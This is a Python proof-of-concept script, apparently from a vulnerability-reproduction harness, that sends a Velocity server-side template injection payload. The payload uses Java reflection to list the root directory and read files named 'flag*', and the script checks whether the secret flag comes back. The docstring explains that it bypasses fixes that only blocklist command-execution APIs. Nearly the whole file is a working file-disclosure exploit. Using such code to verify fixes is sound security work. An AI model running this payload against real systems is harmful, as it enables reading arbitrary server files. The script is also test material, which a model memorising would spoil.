"""Variant (class: server-side template injection, CWE-1336).

Same sink and entry point, but the injected template reads the flag through ``java.io`` only —
it lists ``/``, finds the renamed ``flag<random>.txt`` entry and reads it with a FileReader — so
it never starts a process at all. This defeats a fix that blocklists command execution
(``Runtime``, ``ProcessBuilder``, ``exec``): arbitrary file disclosure through the template
engine remains. It confirms the fix must stop evaluating request data as a template, not block
an execution API.

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# For each entry of "/" whose name starts with "flag", read the file and emit its contents.
payload = (
    '#set($s="")\n'
    '#set($sc=$s.getClass())\n'
    '#set($strC=$sc.forName("java.lang.String"))\n'
    '#set($fileC=$sc.forName("java.io.File"))\n'
    '#set($frC=$sc.forName("java.io.FileReader"))\n'
    '#set($rC=$sc.forName("java.io.Reader"))\n'
    '#set($brC=$sc.forName("java.io.BufferedReader"))\n'
    '#set($colC=$sc.forName("java.util.stream.Collectors"))\n'
    '#set($sysC=$sc.forName("java.lang.System"))\n'
    '#set($root=$fileC.getConstructor($strC).newInstance("/"))\n'
    '#foreach($name in $root.list())\n'
    '#if($name.startsWith("flag"))\n'
    '#set($fr=$frC.getConstructor($strC).newInstance("/$name"))\n'
    '#set($br=$brC.getConstructor($rC).newInstance($fr))\n'
    '#set($out=$br.lines().collect($colC.joining($sysC.lineSeparator())))\n'
    '$out\n'
    '#end\n'
    '#end\n'
)

req = urllib.request.Request(base + "/",
                             data=urllib.parse.urlencode({"text": payload}).encode())
try:
    body = urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
